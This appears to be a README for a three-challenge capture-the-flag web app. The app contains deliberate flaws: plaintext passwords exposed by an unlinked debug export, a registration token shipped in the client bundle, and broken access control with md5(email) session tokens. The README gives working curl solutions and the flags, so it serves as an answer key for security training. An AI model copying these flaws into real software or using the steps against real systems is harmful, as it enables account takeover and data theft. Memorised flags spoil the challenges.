# ridgeline-committee-portal

One deployed app, three TechHunt 2026 challenges (`committee-portal`,
`committee-devportal`, `committee-orgchart`) — each its own page
(per-challenge, one flag form each), sharing one backend since they're
all bugs in the same fictional club-management site. Bug patterns are
pulled directly from the real `techincalcommittee-main` app's API code,
not invented from scratch. Now a SvelteKit + Tailwind app (see
`../../DEPLOYMENT.md`); shared in-memory state lives in
`src/lib/server/state.js`.

The theme is real code too, not just the bugs: `src/routes/layout.css`
carries techincalcommittee-main's actual "cinematic design language"
tokens and `.chip`/`.btn` primitives (verbatim from its own
`src/index.css`, which that project's own comments trace to a Fight
Club fan tribute's boot-terminal aesthetic — see
fightclub-akrist-main/FightClub.jsx). The grain/vignette overlay on
every page is `Ambient` from `@techhunt/ui`, the same real port.

## Running it

```bash
npm install   # from challenges/ root, first time
npm run build && node build/index.js
```

Pages: `/portal`, `/devportal`, `/orgchart`.

## Deployment note

Uses `@sveltejs/adapter-node`, not `adapter-vercel`. All three
challenges share one in-memory `users`/`clubs` state
(`src/lib/server/state.js`) — registering a new user (committee-
devportal) has to still exist when committee-orgchart reads it later,
which only holds if the same process serves every request. Deploy to
Render (or similar), not serverless.

## committee-portal — plaintext password compare

`/api/login` compares passwords with `===`, no hashing. A stale backup
export at `/api/debug/export-users` (never removed after a migration,
never linked from the UI) hands over every account's password in the
clear. Log in with any of them — the flag comes back in the login
response itself, since the point is reusing a leaked plaintext
credential, not reaching any particular role.

Verified against the built server:
```
$ curl -s http://localhost:3008/api/debug/export-users
[{"email":"intern@ridgeline.committee","password":"spring2026",...}]
$ curl -s -X POST http://localhost:3008/api/login -H "Content-Type: application/json" \
    -d '{"email":"intern@ridgeline.committee","password":"spring2026"}'
{"ok":true,...,"flag":"flag{pl41ntext_p4sswords_str1ke_ag41n}"}
```

## committee-devportal — hidden self-registration

`/api/register` isn't linked anywhere and 404s (not 401/403 — doesn't
out itself) without the right `token`. The token lives in
`/assets/app.bundle.js`'s config object, shipped to every visitor.

Verified:
```
$ curl -s http://localhost:3008/assets/app.bundle.js
...signupToken:"RVTC-7f3a9c-onboard"...
$ curl -s -X POST http://localhost:3008/api/register -H "Content-Type: application/json" \
    -d '{"token":"RVTC-7f3a9c-onboard","email":"x@ridgeline.committee","password":"x"}'
{"ok":true,...,"flag":"flag{f0rc3d_br0ws1ng_p4ys_0ff}"}
```

## committee-orgchart — broken access control + forgeable session token

`/api/clubs/:id/notes` never checks that the requesting token's owner
actually owns the club — any valid token reads any club, including the
unlisted "Admin Ops" club (id 99). The session token itself is just
`md5(email)`, with nothing else checked — so a known email address
(the export from committee-portal, above, hands you
`admin@ridgeline.committee`) is enough to mint a working admin token
without ever knowing admin's password.

Verified:
```
$ echo -n "admin@ridgeline.committee" | md5sum
c161582dbf8f707cc014f70e9432f30c  -
$ curl -s http://localhost:3008/api/clubs/99/notes \
    -H "Authorization: Bearer c161582dbf8f707cc014f70e9432f30c"
{"requestedAs":"admin@ridgeline.committee","club":"Admin Ops",
 "notes":"...flag{brok3n_acc3ss_c0ntrol_ftw}"}
```

## TODO (organizer, before this goes live)

- [ ] Deploy to Render (or similar), update `site_url` for all three
      challenges in the hub's `content.ts`
- [ ] Consider rate-limiting `/api/login` and `/api/register` for the
      real event (not done here — this is a CTF target, not production)
